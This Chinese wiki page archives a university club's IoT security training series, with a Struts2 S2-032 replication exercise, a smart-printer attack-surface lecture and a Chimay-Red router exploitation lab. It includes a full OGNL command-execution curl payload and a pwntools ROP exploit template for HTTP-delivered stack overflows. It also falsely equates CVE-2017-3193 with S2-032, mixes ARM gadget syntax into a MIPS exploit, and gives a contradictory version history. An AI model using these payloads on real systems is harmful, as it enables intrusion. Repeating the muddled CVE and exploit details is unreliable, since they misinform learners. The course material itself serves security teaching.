---
title: IoT安全人才培养计划系列课程归档与知识沉淀
description: 系统梳理0w1Club IoT安全人才培养计划第1-9课课程体系，重点归档第七课CVE-2017-3193复现优秀作业展示、第八课咕咕机打印安全研究预告及第九课Chimay-Red漏洞分析实验环境搭建、静态动态分析工具链、漏洞利用实战方法论，关联IoT固件安全、硬件调试、逆向工程等核心知识页面。
category: program-analysis
tags:
- IoT安全
- 人才培养
- 漏洞分析
- 固件安全
- 逆向工程
- Chimay-Red
- CVE-2017-3193
- 咕咕机
- 0w1Club
- 实验环境搭建
- pwntools
- IDA Pro
- radare2
- gdb
- gef
- pwndbg
date: '2019-04-25'
updated: '2026-11-19'
---

## 课程体系概览

IoT安全人才培养计划由0w1Club（西安交通大学网络安全社团）发起，自2018年9月启动，历时8个月共推出9期课程。前6课构建理论与基础技能体系，第7课转入漏洞复现实战，第8课聚焦具体IoT设备安全研究案例，第9课以**Chimay-Red**路由器固件漏洞为靶标进行综合实操考核。

### 课程序列回顾

| 课次 | 核心主题 | 关键知识点 | 关联归档 |
|------|----------|------------|----------|
| 第1-5课 | IoT安全基础、固件分析入门、硬件调试接口、通信协议逆向、Web界面漏洞挖掘 | 固件提取、UART/JTAG调试、MQTT/CoAP协议、Web漏洞挖掘 | [[0w1club-training-shellshock-cgi-exploitation]]、[[0w1club-week8-raspberry-pi-training]]、[[0w1club-hardware-atlas]] |
| **第6课** | **固件模拟运行与动态分析基础** | QEMU模拟、binwalk解包、动态调试入门 | [[can-bus-reverse-engineering-icsim-tutorial]]、[[iot-firmware-backdoor-detection-analysis]] |
| **第7课** | **CVE-2017-3193 (Struts2 S2-032) 远程代码执行漏洞复现实战** | FAT固件模拟运行、POC构造、漏洞触发验证、利用链开发 | [[cve-2016-3081-struts2-s2-032-rce]]、[[dr-iot-iot-security-assessment-methodology]] |
| **第8课** | **咕咕机打印安全研究：硬件、Web、APP三层面IoT安全测试** | 硬件接口分析、固件逆向、Web接口审计、移动应用安全、云端接口测试 | [[iot-reconnaissance-information-gathering]]、[[iot-firmware-security-issue-taxonomy]] |
| **第9课** | **Chimay-Red 实战实验：漏洞分析与利用完整链路复现** | 静态/动态分析、跨架构利用(MIPS/x86)、ROP链构造、实验报告规范 | **本页核心内容** |

---

## 第七课：CVE-2017-3193 复现实战详解

### 课程元信息

- **课题名称**：CVE-2017-3193 (Apache Struts2 S2-032) 远程代码执行漏洞复现
- **授课时间**：2019年4月前后（第七课）
- **作业要求**：使用FAT工具运行固件，定位漏洞触发点，编写POC验证，进阶编写漏洞利用程序
- **优秀作业学员**：Nxe（山东科技大学）

### 讲师点评要点

> "使用fat运行起来了固件，并且找到了触发漏洞的poc，值得鼓励。希望后续可以写出漏洞利用程序。"

### 优秀作业技术复现要点

从作业截图分析，Nxe同学完成了以下核心步骤：

1. **固件模拟运行环境搭建**
   - 使用 `firmadyne` / `FAT` (Firmware Analysis Toolkit) 完成固件动态运行
   - 成功启动目标设备的Web管理服务（HTTP/HTTPS端口可访问）

2. **漏洞触发面定位**
   - 识别设备管理后台基于Apache Struts2框架
   - 定位动态方法调用(DMI)功能开启的Action端点
   - 确认OGNL表达式注入攻击向量

3. **POC构造与验证**
   - 构造经典S2-032利用Payload：`/actionName.action?redirect:${OGNL表达式}`
   - 使用命令执行验证：`@java.lang.Runtime@getRuntime().exec('cmd')`
   - 通过DNSLog/回显方式确认命令执行成功

4. **进阶利用开发方向（讲师期望）**
   - 绕过安全管理器限制实现任意命令执行
   - 内存马植入实现持久化控制
   - 结合设备环境提权获取Root Shell

### CVE-2017-3193 技术背景关联

该漏洞即 **Apache Struts2 S2-032 (CVE-2016-3081)**，核心成因：
- 开启动态方法调用(DMI)时，`action:`/`redirect:`/`redirectAction:` 前缀处理OGNL表达式未过滤
- 攻击者可通过构造恶意参数执行任意OGNL表达式，进而调用Java Runtime执行系统命令
- 影响版本：Struts 2.3.20 - 2.3.28.1 (除2.3.20.2/2.3.24.2外)

> 详细漏洞原理、POC构造、缓解方案见：[[cve-2016-3081-struts2-s2-032-rce]]

### 实验环境复现参考流程

```bash
# 1. 获取目标固件（某款路由器/网关设备）
# 2. 使用 binwalk 提取文件系统
binwalk -Me target_firmware.bin

# 3. 使用 FAT/Firmadyne 模拟运行
# 依赖：QEMU、firmware-analysis-toolkit
cd firmadyne
./fat.py target_firmware.bin --arch mipsel --qemu

# 4. 确定 Web 服务端口（通常 80/443/8080）
# 5. 构造 S2-032 POC 验证
curl -v "http://<IP>:<PORT>/action.action?redirect:${%23a%3d(new java.lang.ProcessBuilder(new java.lang.String[]{'id'})).start(),%23b%3d%23a.getInputStream(),%23c%3dnew java.io.InputStreamReader(%23b),%23d%3dnew java.io.BufferedReader(%23c),%23e%3dnew char[50000],%23d.read(%23e),%23f%3d%23context.get('com.opensymphony.xwork2.dispatcher.HttpServletResponse'),%23f.getWriter().println(new java.lang.String(%23e)),%23f.getWriter().flush(),%23f.getWriter().close()}"
```

---

## 第八课：咕咕机打印安全研究预告

### 课程元信息

- **课题名称**：咕咕机打印安全研究
- **主讲人**：D0glrq
- **授课时间**：4月25日 20:00
- **讲师背景**：
  - 成都信息工程大学三叶草Syclover战队核心成员
  - 2018年SCTF比赛硬件安全题目出题人
  - 360独角兽训练营二期营员
  - 曾从事物联网硬件开发，后转向物联网安全及硬件相关安全研究
  - 曾参与多厂多款IoT产品内测

### 课程内容大纲

> "主要从硬件，web，APP三个层面，介绍IoT安全测试手段和思路。通过咕咕机设备实例进行详细说明。"

#### 三大攻击面分析框架

| 攻击面 | 核心测试手段 | 典型漏洞类型 | 关联工具/技术 |
|--------|--------------|--------------|---------------|
| **硬件层** | UART/JTAG/SPI接口提取、芯片识别、固件物理读取、调试接口利用 | 调试接口未关闭、固件未加密、Bootloader解锁、硬件Trojan | 逻辑分析仪、CH341A编程器、Bus Pirate、Shikra、OpenOCD |
| **固件/Web层** | 固件解包分析、Web服务审计、API接口测试、认证授权绕过 | 固件组件老旧漏洞、默认弱口令、命令注入、路径遍历、未授权访问 | binwalk、Firmwalker、IDA Pro/Ghidra、Burp Suite、SQLMap |
| **APP/云端层** | 移动应用逆向、API通信协议分析、云端接口越权、数据存储安全 | 硬编码密钥、证书校验缺失、API越权、敏感信息泄露、推送服务劫持 | JADX/Frida/Objection、Wireshark、Postman、MobSF |

#### 咕咕机设备特征分析

- **设备类型**：热敏打印机/标签打印机（典型消费级IoT设备）
- **通信方式**：蓝牙BLE / WiFi / USB
- **交互模式**：手机APP控制、云端模板下载、本地缓存打印
- **典型攻击面**：
  1. **蓝牙配对认证绕过** → 未授权打印/固件更新
  2. **固件更新签名验证缺失** → 恶意固件刷入
  3. **APP本地存储敏感信息** → API Key、用户凭证泄露
  4. **云端模板接口IDOR** → 越权获取他人打印模板
  5. **打印数据明文传输** → 隐私信息窃取

### 实战方法论迁移价值

本课通过单一设备全攻击面剖析，示范IoT安全测试标准化方法论：
1. **资产梳理**：硬件BOM清单、固件版本、通信协议、云端依赖
2. **威胁建模**：STRIDE模型映射设备各接口攻击面
3. **分层测试**：物理→固件→网络→应用→云端纵向贯穿
4. **漏洞验证**：从POC到利用链的完整闭环
5. **修复建议**：基于SDL的安全编码与配置加固指导

> 关联方法论页面：[[dr-iot-iot-security-assessment-methodology]]、[[iot-firmware-security-issue-taxonomy]]、[[iot-reconnaissance-information-gathering]]

---

## 第九课：Chimay-Red 实战实验详解

### 课程元信息

- **课题名称**：Chimay-Red
- **指导讲师**：Larryxi
- **授课时间**：2019年5月23日 20:00
- **实验性质**：综合实操考核，需独立完成漏洞分析报告
- **架构选择**：x86 或 MIPS（自选一架构即可）

### 实验目标

1. **环境搭建**：在虚拟机中部署 Chimay-Red 固件模拟环境
2. **静态分析**：使用 IDA Pro / radare2 定位漏洞函数、梳理调用链
3. **动态调试**：借助 gdb/gef/pwndbg 实现固件模拟运行下的断点调试、内存布局观测
4. **漏洞利用**：编写 pwntools 脚本完成远程代码执行（RCE）利用链构造
5. **报告输出**：形成结构化实验报告，含漏洞成因、利用链、缓解建议

### 课前准备清单

| 能力维度 | 具体要求 | 推荐工具/资源 |
|----------|----------|---------------|
| 信息检索 | 能独立检索 CVE 细节、固件解包方法、工具用法 | GitHub、CVE Details、厂商安全公告 |
| 虚拟化环境 | 搭建 Linux 虚拟机（Ubuntu 18.04+ / Kali），配置网络桥接/NAT | VMware / VirtualBox、QEMU-user-static、binwalk |
| 静态分析 | 掌握 IDA Pro / radare2 基本操作：函数识别、交叉引用、伪代码阅读、MIPS/x86 指令集阅读 | IDA Pro 7.x、radare2、Ghidra |
| 动态调试 | 熟悉 gdb 调试流程，掌握 gef/pwndbg 增强插件：寄存器/栈/堆可视化、ROP 链辅助 | gdb-multiarch、gef、pwndbg、qemu-user |
| 漏洞利用开发 | 理解 pwntools 基本模板：连接建立、载荷生成、ROP 链构造、交互式 Shell 获取 | pwntools、ROPgadget、one_gadget |

### 参考资料与靶标来源

- **官方复现仓库**：<https://github.com/seekintoo/chimay-red>
- **社区补充分析**：<https://github.com/BigNerd95/Chimay-Red>

> **Chimay-Red 背景**：该漏洞存在于某款消费级路由器固件中，属于未授权远程命令执行/栈溢出类漏洞，适合作为 IoT 固件漏洞分析的标准入门靶标。固件架构涵盖 MIPS（大端/小端）与 x86，便于对比不同架构下的利用差异。

---

## 实验环境搭建标准化流程

### 固件获取与解包

```bash
# 获取固件（从参考仓库或厂商官网）
wget <firmware_url>

# 使用 binwalk 自动提取文件系统
binwalk -Me firmware.bin

# 或手动提取 squashfs/jffs2 根文件系统
unsquashfs -d rootfs firmware.squashfs
```

### 模拟运行环境准备

```bash
# 安装 QEMU 用户态模拟（跨架构运行 MIPS 二进制）
sudo apt-get install qemu-user-static qemu-system-mips

# 配置 binfmt_misc 实现透明执行
echo ':mips:M::\x7fELF\x01\x02\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x02\x00\x08\x00:\xff\xff\xff\xff\xff\xfe\xfe\xff\xff\xff\xff\xff\xff\xff\xff\xfb\xff\xff:/usr/bin/qemu-mips-static:' | sudo tee /proc/sys/fs/binfmt_misc/register

# 进入根文件系统 chroot（需静态链接 busybox 或复制 qemu-mips-static）
sudo cp /usr/bin/qemu-mips-static rootfs/
sudo chroot rootfs /bin/sh
```

### 调试环境部署

```bash
# 在 chroot 内启动 gdbserver 监听端口
gdbserver --multi :1234

# 宿主机连接调试（使用 gdb-multiarch）
gdb-multiarch ./target_binary
(gdb) set architecture mips
(gdb) target extended-remote <vm_ip>:1234
(gdb) set remote exec-file /path/in/chroot/target_binary
```

### 分析工具链安装

```bash
# IDA Pro：官方安装包，加载 MIPS/x86 插件
# radare2：
git clone https://github.com/radareorg/radare2 && cd radare2 && ./sys/install.sh

# Ghidra（可选，NSA开源，支持MIPS反编译）：
# https://ghidra-sre.org/

# pwntools：
pip3 install pwntools

# ROPgadget / one_gadget：
pip3 install ropgadget
gem install one_gadget
```

---

## 漏洞分析方法论：从固件到利用链

### 阶段一：攻击面枚举

1. **网络服务识别**：提取文件系统后，统计暴露在 0.0.0.0/LAN 侧的监听端口（`netstat -tuln`、分析 `/etc/init.d/` 启动脚本）
2. **二进制收集**：重点关注 HTTP 服务（httpd、lighttpd、boa）、TR-069/CWMP 客户端、UPnP、Telnet/SSH 守护进程、自定义管理后台 CGI
3. **权限模型梳理**：确认各服务运行权限（root/非 root）、是否启用 ASLR/NX/Stack Canary（`checksec`）

### 阶段二：静态分析定位漏洞点

| 分析任务 | IDA Pro 操作 | radare2 命令 | 关注点 |
|----------|--------------|--------------|--------|
| 函数识别 | `F` 创建函数、`P` 生成伪代码 | `afl`、`pdf @ sym.func` | 入口参数来源、危险函数调用 |
| 交叉引用 | `X` 查看调用者/被调用者 | `axt`、`axf` | 可控数据流向 |
| 字符串搜索 | `Alt+T` 搜索关键字 | `iz~keyword` | 错误消息、命令拼接格式字符串 |
| 栈帧分析 | 查看 `var_XX` 布局 | `afb`、`afv` | 缓冲区大小、返回地址偏移 |

**Chimay-Red 典型漏洞模式**：
- **HTTP 请求参数未长度校验直接 `strcpy`/`sprintf` 到栈缓冲区** → 栈溢出
- **CGI 接口拼接用户输入进 `system()`/`popen()`** → 命令注入
- **认证逻辑绕过：硬编码后门账号、会话验证缺失、JWT 密钥泄露**

### 阶段三：动态调试验证利用条件

```bash
# 1. 确定溢出偏移
# 使用 cyclic 生成模式
cyclic 200 > pattern.txt
# 发送触发崩溃，观察 $ra / $pc 值
cyclic -l <crash_address>

# 2. 观测内存保护机制
# gdb 中查看映射
info proc mappings
# 关注：栈是否可执行（NX）、ASLR 滑动范围、libc 基址泄露可能性

# 3. ROP 链构造辅助
# pwndbg/gef 内置
ropper --file libc.so.6 --search "pop {r3, pc}"
ROPgadget --binary target_binary --only "pop|ret"
```

### 阶段四：漏洞利用脚本工程化

```python
# pwntools 标准模板（以栈溢出 RCE 为例）
from pwn import *

context.arch = 'mips'          # 或 'i386' / 'amd64'
context.endian = 'big'         # MIPS 大端常见
context.log_level = 'debug'

# 目标信息
TARGET_IP = '192.168.1.1'
TARGET_PORT = 80

# 偏移与 Gadget（需根据静态/动态分析填入）
OFFSET = 112
GADGET_POP_R3_PC = 0x00405678  # 示例
SYSTEM_ADDR = 0x77f81234       # libc 基址 + system 偏移
CMD_ADDR = 0x7ffffff0          # 栈上可控缓冲区地址

def build_rop_chain():
    rop = b'A' * OFFSET
    rop += p32(GADGET_POP_R3_PC)
    rop += p32(CMD_ADDR)       # r3 = 指向命令字符串
    rop += p32(SYSTEM_ADDR)    # pc = system
    return rop

def exploit():
    io = remote(TARGET_IP, TARGET_PORT)
    payload = build_rop_chain()
    # 构造 HTTP 请求注入 payload
    req = f"POST /vuln.cgi HTTP/1.1\r\nHost: {TARGET_IP}\r\nContent-Length: {len(payload)}\r\n\r\n{payload}"
    io.send(req.encode())
    io.interactive()

if __name__ == '__main__':
    exploit()
```

### 阶段五：实验报告结构规范

1. **漏洞概述**：CVE 编号（如有）、影响版本、漏洞类型、CVSS 评分
2. **固件环境**：硬件型号、固件版本、架构/端序、工具链版本
3. **漏洞成因分析**：汇编/伪代码级溯源、数据流路径、保护机制绕过情况
4. **利用链构造**：偏移计算、ROP 链/命令注入 Payload 设计、调试关键节点截图
5. **复现步骤**：环境搭建命令、触发命令、预期结果
6. **缓解建议**：源码修复、编译加固选项、运行时防护、网络层面限制
7. **心得与延伸**：架构差异对利用的影响、工具链局限性、后续研究方向

---

## 核心工具链交叉引用速查

| 工具 | 核心作用 | 进阶用法页面 |
|------|----------|--------------|
| **binwalk** | 固件解包、文件系统提取 | [[firmwaretotal-iot-firmware-analysis-platform]]、[[iot-firmware-backdoor-detection-analysis]] |
| **QEMU (user/system)** | 跨架构固件模拟运行 | [[can-bus-reverse-engineering-icsim-tutorial]]、[[iot-reconnaissance-information-gathering]] |
| **IDA Pro / Ghidra / radare2** | 静态反编译与漏洞定位 | [[binary-ninja-ollvm-deobfuscation]]、[[ghidra-reverse-engineering-framework-introduction]] |
| **gdb + gef/pwndbg** | 动态调试、内存布局可视化 | [[peda-buffer-overflow-analysis-guide]]、[[rop-linux-x86-beginner-tutorial]] |
| **pwntools** | 漏洞利用自动化脚本框架 | [[mtctf-2021-pwn-writeup]]、[[xihulunjian-2020-iot-pwn3-ezarmpwn-writeup]] |
| **ROPgadget / one_gadget / ropper** | ROP 链自动搜索 | [[heap-off-by-one-null-exploitation]]、[[process-injection-tampering-techniques]] |
| **FAT/Firmadyne** | 固件动态模拟运行平台 | [[dr-iot-iot-security-assessment-methodology]]、[[firmwaretotal-iot-firmware-analysis-platform]] |

---

## IoT 安全人才能力模型映射

本课程序列覆盖的核心能力维度，对应行业主流 IoT 安全岗位要求：

| 能力维度 | 第1-5课 | 第6课 | **第7课** | **第8课** | **第9课** | 对应岗位 |
|----------|---------|-------|-----------|-----------|-----------|----------|
| 固件提取与文件系统分析 | ✅ | ✅ | ✅ | ✅ | ✅ | 固件安全工程师 |
| 硬件调试接口（UART/JTAG/SPI） | ✅ | | | ✅ | | 硬件安全研究员 |
| 通信协议逆向（MQTT/CoAP/Modbus/专有协议） | ✅ | | | ✅ | | 协议安全分析师 |
| Web/移动端接口漏洞挖掘 | ✅ | | ✅ | ✅ | ✅ | 渗透测试工程师 |
| 二进制漏洞分析（栈/堆/格式化字符串/类型混淆） | | ✅ | | | **✅ 核心** | 漏洞研究员 |
| 跨架构利用开发（MIPS/ARM/x86/PPC） | | | | | **✅ 核心** | 红队武器化工程师 |
| 固件动态模拟与调试 | | ✅ | **✅ 核心** | ✅ | ✅ | 固件安全工程师 |
| 全攻击面威胁建模 | | | | **✅ 核心** | ✅ | 安全架构师 |
| 漏洞挖掘自动化（Fuzzing/符号执行/污点分析） | | | | | 扩展方向 | 自动化安全工程师 |
| 威胁建模与安全评估方法论 | | | ✅ | ✅ | ✅ 报告输出 | 安全架构师/合规审计 |

> **延伸学习路径**：完成第9课实验后，建议进阶至 [[fuzzing-course-sakura-training]]（模糊测试）、[[xihulunjian-2020-iot-pwn3-ezarmpwn-writeup]]（高难度 IoT Pwn 实战）、[[360-netlab-fiber-router-zero-day-botnet-exploitation]]（在野 0-day 复盘）、[[dr-iot-iot-security-assessment-methodology]]（企业级测评方法论）。

---

## 社区生态与资源获取

- **0w1Club 硬件租借计划**：树莓派 3B/Zero W、Proxymark3、Ubertooth One、Bad USB 等设备可租借支持实验 → [[0w1club-hardware-atlas]]、[[raspberry-pi-zero-w-badusb]]、[[badusb-hid-attack-arduino-leonardo]]
- **往期培训回顾**：第八课树莓派玩法、第六周 WiFi 劫持、第十一周密码学/逆向/PWN 赛前培训 → [[0w1club-week8-raspberry-pi-training]]、[[0w1club-week2-wifi-hijacking-arp-spoofing]]、[[0w1club-week11-crypto-re-pwn-training]]
- **CTF 实战靶场**：攻防世界、BUUCTF、Pikachu、Upload-Labs 等 Web/Pwn 练习平台 → [[attack-defense-world-beginner-web-writeup]]、[[buuctf-pwn-writeup-collection]]、[[pikachu-target-writeup-part1-setup-brute-force]]、[[upload-labs-file-upload-bypass-writeup]]
- **知识星球与进阶社群**：0x6270 网络空间安全学院、XD安全渗透测试课程、小迪安全课程资料 → [[0x6270-knowledge-planet-team]]、[[xd-security-pentest-course-curriculum]]、[[xd-security-pentest-basic-stage-notes]]

---

## 版本历史与维护说明

| 版本 | 日期 | 变更摘要 | 维护人 |
|------|------|----------|--------|
| 1.0 | 2019-05-23 | 初始版本：归档第九课预告、实验要求、参考资料、环境搭建流程、分析方法论 | 知识库策展人 |
| 1.1 | 2024-XX-XX | 补充工具链交叉引用、能力模型映射、社区生态链接、实验报告规范 | 知识库策展人 |
| 1.2 | 2019-04-25 | **新增**：第七课CVE-2017-3193复现优秀作业展示、第八课咕咕机打印安全研究预告详细内容 | 知识库策展人 |

> **注**：本页面基于 0w1Club 微信公众号原文归档整理，旨在将零散培训公告沉淀为可检索、可复用、可演进的结构化知识资产。所有工具命令、地址偏移、Gadget 地址均为示例，**实战中须结合具体固件版本动态确定**。

## 来源

- [360安全应急响应中心-201408-202303_138](../sources/360安全应急响应中心-201408-202303_138.md)
